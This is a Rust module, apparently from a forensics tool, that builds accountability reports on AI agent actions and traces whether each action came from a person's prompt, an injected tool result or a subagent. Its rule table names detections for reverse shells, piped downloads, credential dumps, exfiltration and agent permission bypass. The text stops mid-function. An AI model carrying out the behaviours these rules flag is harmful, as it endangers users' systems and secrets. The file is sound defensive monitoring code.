//! Accountability: for every consequential action, who asked (instruction),
//! what was allowed (authority), what the agent did (action), and whether
//! it went beyond the instruction (gap). Everything comes from the case;
//! the report never upgrades an evidence state and never calls anything
//! "authorized".

pub mod authority;
pub mod certification;
pub mod gaps;
pub mod render;

pub use authority::{looks_like_agent_launch, parse_config, permission_file_re, session_authority};
pub use certification::{certification, CertFields, CertInput};
pub use gaps::{gap_codes, outside_content, GapCode};
pub use render::{html, markdown, write_html, write_json, write_markdown};

use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, HashMap, HashSet};

pub const SCHEMA: &str = "dfir-ai.accountability/1";

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Options {
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub session_id: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub since: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub until: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub finding: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Report {
    pub schema: String,
    pub generated_utc: String,
    pub tool_version: String,
    pub case: Header,
    pub filter: Options,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub actions: Vec<Row>,
    pub summary: Summary,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub limits: Vec<String>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Header {
    pub case_id: String,
    pub host: String,
    pub os: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub operator_os_user: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub operator_asserted: String,
    pub created_utc: String,
    pub seal_digest: String,
    pub signed: bool,
    pub signature_valid: bool,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub signer_key: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub signer_fingerprint: String,
    pub anchored: bool,
    pub verify: VerifySummary,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub rounds: Vec<RoundInfo>,
    pub authorization: Authorization,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub accounts: Vec<AccountInfo>,
    pub simulated: bool,
    pub events: usize,
    pub findings: usize,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct VerifySummary {
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub depth: String,
    pub result: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub problems: Vec<String>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct RoundInfo {
    pub round: i64,
    pub started_utc: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub completed_utc: String,
    pub collector_version: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub signer: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub prior_integrity: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Authorization {
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub reference: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub records: Vec<AuthRecord>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct AuthRecord {
    pub by: String,
    pub basis: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub reference: String,
    pub recorded_by: String,
    pub ts_utc: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub seal_digest: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct AccountInfo {
    pub key: String,
    pub label: String,
    pub product: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub email: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub org: String,
    pub known: bool,
    pub actions: usize,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Row {
    pub index: usize,
    pub session_id: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub agent_id: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub product: String,
    pub account: String,
    pub class: String,
    pub findings: Vec<FindingRef>,
    pub instruction: Instruction,
    pub authority: Authority,
    pub action: Action,
    pub gaps: Vec<Gap>,
    /// Unified attribution verdict for this row: where the instruction
    /// that led to the action came from.
    #[serde(default)]
    pub verdict: Attribution,
}

/// Where the instruction behind an action came from, composed from
/// the provenance trigger, the actor labels, and the injection chain.
/// `source` is one of `operator_prompt`, `injected_tool_result`,
/// `subagent`, or `unknown`.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Attribution {
    #[serde(default)]
    pub source: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub reason: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct FindingRef {
    pub rule_id: String,
    pub severity: String,
    pub title: String,
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub chain: bool,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Instruction {
    pub trigger: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub trigger_ref: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub trigger_detail: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub prompt: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub prompt_ref: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub prompt_time: String,
    pub statement: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Authority {
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub session_permission_mode: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub headless_launch: Option<Indicator>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub configs: Vec<ConfigState>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub changed: Vec<ConfigChange>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub agent_writes: Vec<Indicator>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub indicators: Vec<Indicator>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub mcp_servers: Vec<String>,
    pub statement: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct ConfigState {
    pub path: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub product: String,
    pub artifact_id: String,
    pub round: i64,
    pub collected_utc: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub default_mode: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub allow: Vec<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub deny: Vec<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub ask: Vec<String>,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub disable_bypass_mode: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub hooks: Vec<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub bypass_markers: Vec<String>,
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub enable_all_project_mcp: bool,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub enabled_project_servers: Vec<String>,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub note: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct ConfigChange {
    pub path: String,
    pub before: ConfigState,
    pub after: ConfigState,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Indicator {
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub rule_id: String,
    pub text: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub evidence: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub session_id: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub timestamp: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Action {
    pub event_id: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub timestamp: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub tool: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub mcp_server: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub command: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub file: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub network_destination: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub target: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub summary: String,
    pub state: String,
    pub state_label: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub witness: String,
    pub evidence: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub chain_steps: Vec<ChainStep>,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub narrative: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct ChainStep {
    pub step: String,
    pub timestamp: String,
    pub summary: String,
    pub evidence: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Gap {
    pub code: String,
    pub reason: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Summary {
    pub actions: usize,
    pub sessions: usize,
    pub actions_with_gaps: usize,
    pub by_gap: BTreeMap<String, usize>,
    pub by_trigger: BTreeMap<String, usize>,
    pub by_class: BTreeMap<String, usize>,
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub by_source: BTreeMap<String, usize>,
}

/// One event, as the report needs it. `event_type` uses the schema names
/// (`human_prompt`, `tool_call`, `tool_result`, `model_response`,
/// `session_meta`, `agent_spawn`, `agent_message`).
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Event {
    pub event_id: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub session_id: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub agent_id: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub product: String,
    pub event_type: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub timestamp: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub tool: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub mcp_server: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub mcp_tool: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub tool_call_id: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub action: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub file: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub command: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub network_destination: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub summary: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub corroboration: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub witness_note: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub source_path: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub source_artifact: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub source_offset: String,
}

impl Event {
    pub fn full_command(&self) -> String {
        if !self.command.is_empty() {
            return self.command.clone();
        }
        if !self.summary.is_empty() {
            return self.summary.clone();
        }
        String::new()
    }
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Finding {
    pub rule_id: String,
    pub severity: String,
    pub title: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub description: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub session_id: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub class: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub evidence_refs: Vec<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub chain_steps: Vec<ChainStep>,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub timestamp: String,
}

/// Everything Build needs, already gathered from the case.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Input {
    pub events: Vec<Event>,
    pub findings: Vec<Finding>,
    pub header: Header,
    pub configs: Vec<ConfigState>,
    pub changed: Vec<ConfigChange>,
    pub mcp_servers: Vec<String>,
    pub launch_cmds: Vec<String>,
    pub headless: Vec<Indicator>,
    pub indicators: Vec<Indicator>,
    pub tool_version: String,
    pub generated_utc: String,
    pub timezone: String,
    pub collector_version: String,
    pub collector_binary: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Trigger {
    pub kind: String,
    pub ref_: String,
    pub detail: String,
    pub prompt: String,
    pub prompt_ref: String,
    pub prompt_time: String,
    pub prompt_idx: i64,
    pub trigger_idx: i64,
    pub lookback: usize,
}

pub fn state_label(state: &str) -> &'static str {
    match state {
        "REQUESTED" => "ASKED",
        "REPORTED" => "CLAIMED",
        "OBSERVED" => "RECORDED",
        "PARTIALLY_CORROBORATED" => "PARTLY CONFIRMED",
        "CORROBORATED" => "CONFIRMED",
        "CONTRADICTED" => "DISPROVED",
        _ => "UNKNOWN",
    }
}

pub fn evidence_ref(ev: &Event) -> String {
    if !ev.source_path.is_empty() {
        return ev.source_path.clone();
    }
    if !ev.source_artifact.is_empty() {
        return format!("{}:{}", ev.source_artifact, ev.source_offset);
    }
    ev.event_id.clone()
}

fn ref_index(events: &[Event]) -> HashMap<String, usize> {
    let mut m = HashMap::new();
    for (i, ev) in events.iter().enumerate() {
        m.insert(ev.event_id.clone(), i);
    }
    m
}

fn event_for_ref(idx: &HashMap<String, usize>, r: &str) -> Option<usize> {
    // Evidence refs look like `path:line` or `artifact:offset`; the event
    // id is the part before the first ':' when it matches, else the whole ref.
    if let Some(i) = idx.get(r) {
        return Some(*i);
    }
    if let Some((head, _)) = r.split_once(':') {
        if let Some(i) = idx.get(head) {
            return Some(*i);
        }
    }
    None
}

fn is_action(ev: &Event) -> bool {
    matches!(
        ev.event_type.as_str(),
        "tool_call" | "agent_spawn" | "agent_message" | "model_response"
    )
}

fn within(ts: &str, since: &str, until: &str) -> bool {
    if ts.is_empty() {
        return since.is_empty() && until.is_empty();
    }
    if !since.is_empty() && ts < since {
        return false;
    }
    if !until.is_empty() && ts > until {
        return false;
    }
    true
}

fn class_rank(c: &str) -> i32 {
    match c {
        "other" => 0,
        "execution" => 1,
        "config_change" => 2,
        "credential" => 3,
        "exfiltration" => 4,
        "destructive" => 5,
        "cloud_destructive" => 6,
        _ => 0,
    }
}

fn sev_rank(s: &str) -> i32 {
    match s {
        "INFO" => 0,
        "LOW" => 1,
        "MEDIUM" => 2,
        "HIGH" => 3,
        "CRITICAL" => 4,
        _ => 0,
    }
}

fn consequential_rules() -> HashMap<&'static str, &'static str> {
    let mut m = HashMap::new();
    for (k, v) in [
        ("DESTRUCTIVE_COMMAND", "destructive"),
        ("DISK_WIPE", "destructive"),
        ("LOG_DELETION", "destructive"),
        ("HISTORY_CLEARING", "destructive"),
        ("OS_LOG_TAMPER", "destructive"),
        ("BULK_FILE_ENCRYPTION", "destructive"),
        ("TIMESTOMP_COMMAND", "destructive"),
        ("SESSION_TAMPERING", "destructive"),
        ("CHAIN_ACTION_THEN_LOG_TAMPER", "destructive"),
        ("CHAIN_MCP_RESULT_TO_DESTRUCTIVE", "destructive"),
        ("CLOUD_DATA_DESTRUCTION", "cloud_destructive"),
        ("CLOUD_RESOURCE_DELETION", "cloud_destructive"),
        ("CLOUD_RECOVERY_PROTECTION_REMOVED", "cloud_destructive"),
        ("CLOUD_DESTRUCTIVE_BURST", "cloud_destructive"),
        ("CLOUD_LOGGING_DISABLE", "cloud_destructive"),
        ("POTENTIAL_DATA_EXFILTRATION", "exfiltration"),
        ("EGRESS_VIA_TRUSTED_SERVICE", "exfiltration"),
        ("GITHUB_EXFIL_REPO_CREATE", "exfiltration"),
        ("CURL_FILE_UPLOAD", "exfiltration"),
        ("CLOUD_STORAGE_UPLOAD", "exfiltration"),
        ("REMOTE_COPY_TO_HOST", "exfiltration"),
        ("GIT_PUSH_TO_URL", "exfiltration"),
        ("WEBHOOK_C2_EXFIL", "exfiltration"),
        ("DNS_EXFIL_LABELS", "exfiltration"),
        ("ENV_DUMP_TO_NETWORK", "exfiltration"),
        ("PASTE_SITE_DESTINATION", "exfiltration"),
        ("UNEXPECTED_NETWORK_DESTINATION", "exfiltration"),
        ("PACKAGE_PUBLISH", "exfiltration"),
        ("DNS_TUNNEL_TOOL", "exfiltration"),
        ("CHAIN_SECRET_TO_EXFIL", "exfiltration"),
        ("CHAIN_SUBAGENT_CROSS_TALK_EXFIL", "exfiltration"),
        ("CHAIN_INJECTION_TO_PUSH", "exfiltration"),
        ("SECRET_ACCESS", "credential"),
        ("SENSITIVE_FILE_READ", "credential"),
        ("POTENTIAL_SECRET_EXPOSURE", "credential"),
        ("HEADLESS_AGENT_SECRET_HUNT", "credential"),
        ("CLOUD_CREDENTIAL_EXPORT", "credential"),
        ("CLOUD_METADATA_ACCESS", "credential"),
        ("SSH_PRIVATE_KEY_READ", "credential"),
        ("GIT_CREDENTIAL_EXPOSURE", "credential"),
        ("KUBE_SECRET_DUMP", "credential"),
        ("CREDENTIAL_DIR_ARCHIVE", "credential"),
        ("BROWSER_CREDENTIAL_ACCESS", "credential"),
        ("SHADOW_FILE_ACCESS", "credential"),
        ("MEMORY_CREDENTIAL_DUMP", "credential"),
        ("LSASS_CREDENTIAL_DUMP", "credential"),
        ("TERRAFORM_STATE_ACCESS", "credential"),
        ("AGENT_CREDENTIAL_STORE_ACCESS", "credential"),
        ("TOOLCHAIN_CREDENTIAL_FILE_ACCESS", "credential"),
        ("ENV_SECRET_ECHO", "credential"),
        ("AGENT_SELF_MODIFICATION", "config_change"),
        ("INSTRUCTION_FILE_WRITTEN_BY_AGENT", "config_change"),
        ("INSTRUCTION_FROM_TOOL_RESULT", "config_change"),
        ("INSTRUCTION_INJECTION_PHRASE", "config_change"),
        ("INSTRUCTION_WRITTEN_BY_SUBAGENT", "config_change"),
        ("AGENT_CONFIG_SHELL_WRITE", "config_change"),
        ("AGENT_ADDS_MCP_SERVER", "config_change"),
        ("CONFIG_HOOK_REMOTE_FETCH", "config_change"),
        ("GIT_HOOK_INSTALL", "config_change"),
        ("SSH_KEY_WRITE", "config_change"),
        ("SHELL_RC_PERSISTENCE", "config_change"),
        ("CRON_PERSISTENCE", "config_change"),
        ("SERVICE_PERSISTENCE", "config_change"),
        ("PERMISSION_ESCALATION", "config_change"),
        ("NESTED_AGENT_PERMISSION_BYPASS", "config_change"),
        ("CHAIN_CONTEXT_POISON_TO_EXEC", "config_change"),
        ("CHAIN_ORPHAN_PERSISTENCE", "config_change"),
        ("CURL_PIPE_SHELL", "execution"),
        ("BASE64_PIPE_SHELL", "execution"),
        ("DOWNLOAD_THEN_EXECUTE", "execution"),
        ("ENCODED_PAYLOAD_EXECUTED", "execution"),
        ("REVERSE_SHELL", "execution"),
        ("CHAIN_DOWNLOAD_AND_EXECUTE", "execution"),
    ] {
        m.insert(k, v);
    }
    m
}

fn is_building_block(f: &Finding) -> bool {
    f.class == "building_block"
}

fn consequential(f: &Finding) -> Option<String> {
    if is_building_block(f) {
        return None;
    }
    if let Some(cls) = consequential_rules().get(f.rule_id.as_str()) {
        return Some(cls.to_string());
    }
    if sev_rank(&f.severity) >= sev_rank("HIGH") {
        return Some(class_from_rule_id(&f.rule_id));
    }
    None
}

fn class_from_rule_id(id: &str) -> String {
    let contains = |subs: &[&str]| subs.iter().any(|s| id.contains(s));
    if contains(&["WIPE", "DESTR", "DELET", "TAMPER", "ENCRYPT"]) {
        "destructive".to_string()
    } else if contains(&["EXFIL", "UPLOAD", "NETWORK", "PUSH", "EGRESS", "C2"]) {
        "exfiltration".to_string()
    } else if contains(&["SECRET", "CREDENTIAL", "KEY", "TOKEN", "PASSWORD"]) {
        "credential".to_string()
    } else if contains(&[
        "CONFIG",
        "HOOK",
        "MCP",
        "INSTRUCTION",
        "PERMISSION",
        "PERSIST",
    ]) {
        "config_change".to_string()
    } else if contains(&["EXEC", "SHELL", "PAYLOAD"]) {
        "execution".to_string()
    } else {
        "other".to_string()
    }
}

pub fn trim_to(s: &str, n: usize) -> String {
    let t = s.trim();
    let chars: Vec<char> = t.chars().collect();
    if chars.len() > n {
        let mut out: String = chars[..n].iter().collect();
        out.push('…');
        out
    } else {
        t.to_string()
    }
}

pub fn quote(s: &str, n: usize) -> String {
    format!("\"{}\"", trim_to(s, n))
}

#[allow(clippy::collapsible_match)]
fn trigger_for(events: &[Event], idxs: &[usize], at: usize) -> Trigger {
    let pos = idxs.binary_search(&at).unwrap_or_else(|e| e);
    let mut t = Trigger {
        kind: "unknown".to_string(),
        prompt_idx: -1,
        trigger_idx: -1,
        ..Default::default()
    };
    let mut k = pos as i64 - 1;
    while k >= 0 && k >= pos as i64 - 200 {
        t.lookback += 1;
        let ev = &events[idxs[k as usize]];
        match ev.event_type.as_str() {
            "human_prompt" => {
                if t.kind == "unknown" {
                    t.kind = "human_prompt".to_string();
                    t.ref_ = evidence_ref(ev);
                    t.detail = trim_to(&ev.summary, 120);
                    t.trigger_idx = idxs[k as usize] as i64;
                }
                t.prompt = trim_to(&ev.summary, 120);
                t.prompt_ref = evidence_ref(ev);
                t.prompt_time = ev.timestamp.clone();
                t.prompt_idx = idxs[k as usize] as i64;
                return t;
            }
            "tool_result" => {
                if t.kind == "unknown" {
                    let src = tool_source(events, idxs, k as usize, ev);
                    if is_write_tool(&src) {
                        k -= 1;
                        continue;
                    }
                    t.kind = "tool_result".to_string();
                    t.ref_ = evidence_ref(ev);
                    t.detail = src;
                    t.trigger_idx = idxs[k as usize] as i64;
                }
            }
            _ => {}
        }
        k -= 1;
    }
    t
}

fn tool_source(events: &[Event], idxs: &[usize], k: usize, res: &Event) -> String {
    let mut src = res.tool.clone();
    let mut server = res.mcp_server.clone();
    let mut tool = res.mcp_tool.clone();
    if server.is_empty() && !res.tool_call_id.is_empty() {
        let mut j = k as i64 - 1;
        while j >= 0 && j >= k as i64 - 500 {
            let c = &events[idxs[j as usize]];
            if c.event_type == "tool_call" && c.tool_call_id == res.tool_call_id {
                src = c.tool.clone();
                server = c.mcp_server.clone();
                tool = c.mcp_tool.clone();
                break;
            }
            j -= 1;
        }
    }
    if !server.is_empty() {
        if !tool.is_empty() {
            return format!("mcp:{server}/{tool}");
        }
        return format!("mcp:{server}");
    }
    if src.is_empty() {
        "tool_result".to_string()
    } else {
        src
    }
}

fn is_write_tool(name: &str) -> bool {
    matches!(
        name.to_lowercase().as_str(),
        "write"
            | "edit"
            | "multiedit"
            | "notebookedit"
            | "write_to_file"
            | "replace_in_file"
            | "apply_patch"
            | "edit_file"
            | "create_file"
            | "str_replace_editor"
            | "str_replace_based_edit_tool"
    )
}

fn instruction(events: &[Event], trig: &Trigger) -> Instruction {
    let mut in_ = Instruction {
        trigger: trig.kind.clone(),
        trigger_ref: trig.ref_.clone(),
        trigger_detail: trig.detail.clone(),
        prompt: trig.prompt.clone(),
        prompt_ref: trig.prompt_ref.clone(),
        prompt_time: trig.prompt_time.clone(),
        statement: String::new(),
    };
    let _ = events;
    match trig.kind.as_str() {
        "human_prompt" => {
            in_.statement = format!(
                "A person asked, in this session: {}",
                quote(&in_.prompt, 160)
            );
        }
        "tool_result" => {
            if outside_content(&trig.detail) {
                in_.statement = format!(
                    "No human asked for this; it followed content that came back from {}.",
                    trig.detail
                );
                if !in_.prompt.is_empty() {
                    in_.statement += &format!(
                        " The nearest earlier request from a person was: {}",
                        quote(&in_.prompt, 120)
                    );
                }
            } else if !in_.prompt.is_empty() {
                in_.statement = format!(
                    "A person asked, in this session: {} — the input right before this action was the output of the agent's own earlier {} step, not a new request.",
                    quote(&in_.prompt, 160),
                    trig.detail
                );
            } else {
                in_.statement = format!(
                    "No human prompt precedes this action in the session's evidence; the input before it was output from {}.",
                    trig.detail
                );
            }
        }
        _ => {
            in_.statement = "No preceding human prompt or tool result is in the evidence for this session (the transcript may start after the request, or the agent was started without one).".to_string();
        }
    }
    in_
}

fn action(events: &[Event], idxs: &[usize], at: usize, steps: &[ChainStep]) -> Action {
    let ev = &events[at];
    let mut a = Action {
        event_id: ev.event_id.clone(),
        timestamp: ev.timestamp.clone(),
        tool: ev.tool.clone(),
        mcp_server: ev.mcp_server.clone(),
        command: String::new(),
        file: ev.file.clone(),
        network_destination: ev.network_destination.clone(),
        target: String::new(),
        summary: ev.summary.clone(),
        state: ev.corroboration.clone(),
        state_label: state_label(&ev.corroboration).to_string(),
        witness: ev.witness_note.clone(),
        evidence: evidence_ref(ev),
        chain_steps: steps.to_vec(),
        narrative: String::new(),
    };
    if !ev.mcp_tool.is_empty() {
        a.tool = format!("mcp:{}/{}", ev.mcp_server, ev.mcp_tool);
    }
    if !ev.command.is_empty() {
        a.command = mask_secrets(&ev.command);
    }
    a.target = target(ev);
    let pos = idxs.binary_search(&at).unwrap_or_else(|e| e);
    let mut k = pos + 1;
    while k < idxs.len() && k <= pos + 40 {
        let n = &events[idxs[k]];
        if n.event_type == "human_prompt" {
            break;
        }
        if n.event_type == "model_response" && !n.summary.is_empty() && n.tool.is_empty() {
            a.narrative = n.summary.clone();
            break;
        }
        k += 1;
    }
    a
}

fn target(ev: &Event) -> String {
    if !ev.file.is_empty() {
        return ev.file.clone();
    }
    if !ev.network_destination.is_empty() {
        return ev.network_destination.clone();
    }
    let cmd = ev.full_command();
    if cmd.is_empty() {
        return String::new();
    }
    if let Some(t) = db_target(&cmd) {
        return t;
    }
    for pat in ["rm -rf ", "rm -fr ", "rm -r ", "rm -f ", "rm "] {
        if let Some(i) = cmd.find(pat) {
            let mut paths = Vec::new();
            for r in cmd[i + pat.len()..].split_whitespace() {
                if r.starts_with('-') {
                    continue;
                }
                if r.contains([';', '|', '&']) {
                    break;
                }
                paths.push(r.to_string());
            }
            if !paths.is_empty() {
                return paths.join(" ");
            }
        }
    }
    String::new()
}

fn db_target(cmd: &str) -> Option<String> {
    let up = cmd.to_uppercase();
    for kw in [
        "DROP DATABASE ",
        "DROP TABLE ",
        "DROP SCHEMA ",
        "TRUNCATE TABLE ",
        "TRUNCATE ",
        "DELETE FROM ",
    ] {
        if let Some(i) = up.find(kw) {
            let rest = cmd[i + kw.len()..].trim_start_matches(' ');
            let rest = rest.strip_prefix("IF EXISTS ").unwrap_or(rest);
            let rest = rest.strip_prefix("if exists ").unwrap_or(rest);
            let name = rest
                .split([';', ' ', '\'', '"', ')'])
                .next()
                .unwrap_or("")
                .trim();
            if !name.is_empty() {
                return Some(name.to_string());
            }
        }
    }
    None
}

fn mask_secrets(cmd: &str) -> String {
    let words: Vec<String> = cmd.split_whitespace().map(str::to_string).collect();
    let mut out = words.clone();
    for i in 0..words.len() {
        let w = &words[i];
        let lw = w.to_lowercase();
        if (lw.starts_with("bearer") || lw.starts_with("basic")) && i + 1 < out.len() {
            out[i + 1] = mask(&out[i + 1]);
        } else if lw.contains("token=")
            || lw.contains("secret=")
            || lw.contains("password=")
            || lw.contains("api_key=")
            || lw.contains("apikey=")
        {
            if let Some(j) = w.find('=') {
                if j > 0 {
                    out[i] = format!("{}={}", &w[..j], mask(&w[j + 1..]));
                }
            }
        } else if (w.starts_with("AKIA") && w.len() == 20)
            || (w.starts_with("ASIA") && w.len() == 20)
            || (w.starts_with("sk-") && w.len() > 20)
            || w.starts_with("ghp_")
            || w.starts_with("xox")
        {
            out[i] = mask(w);
        }
    }
    out.join(" ")
}

fn mask(s: &str) -> String {
    let lead = s.len() - s.trim_start_matches(['\'', '"']).len();
    let trail = s.len() - s.trim_end_matches(['\'', '"']).len();
    let q1 = &s[..lead];
    let q2 = &s[s.len() - trail..];
    let v = &s[lead..s.len() - trail];
    let v = if v.starts_with('$') {
        v.to_string()
    } else if v.len() <= 6 {
        "***".to_string()
    } else {
        format!("{}…(masked)", &v[..3.min(v.len())])
    };
    format!("{q1}{v}{q2}")
}

fn limits(input: &Input, rep: &Report) -> Vec<String> {
    let mut out = Vec::new();
    if rep.case.simulated {
        out.push("This case was collected from a profile written by `dfir-ai simulate`; it is synthetic and not evidence of a real incident.".to_string());
    }
    out.push("No OS telemetry (auditd, Sysmon, EDR) or cloud audit log was imported: actions are OBSERVED in the agent's own transcript, not CORROBORATED by a second witness, unless the host witness says otherwise.".to_string());
    out.push("No host witness record (witness.json) is in the package: whether the files the agent claimed to write exist was not asked at acquisition time.".to_string());
    let mut gaps: Vec<String> = Vec::new();
    for f in &input.findings {
        if matches!(
            f.rule_id.as_str(),
            "TRANSCRIPT_DELETED"
                | "TRANSCRIPT_TRUNCATED"
                | "TRANSCRIPT_REWRITTEN"
                | "TRANSCRIPT_REPLACED"
                | "TRACE_GAP"
                | "SESSION_TAMPERING"
                | "LOG_DELETION"
        ) && !gaps.contains(&f.rule_id)
        {
            gaps.push(f.rule_id.clone());
        }
    }
    if !gaps.is_empty() {
        gaps.sort();
        out.push(format!(
            "Transcripts were deleted, truncated or rewritten before or during collection ({}): actions in the missing parts are not in this report.",
            gaps.join(", ")
        ));
    }
    out.push("Vendor-side records (the agent provider's API and console logs) were not imported; this report covers what the machine kept.".to_string());
    if input.configs.is_empty() {
        out.push("No permission-bearing configuration file was collected; the authority column relies on the transcript's own permission record and case-wide findings only.".to_string());
    } else if let Some(last) = input.configs.last() {
        out.push(format!(
            "Permission state is as captured at collection time (round {}, {}), which is after the actions; a setting changed between an action and the collection is only visible where a transcript recorded the change.",
            last.round, last.collected_utc
        ));
    }
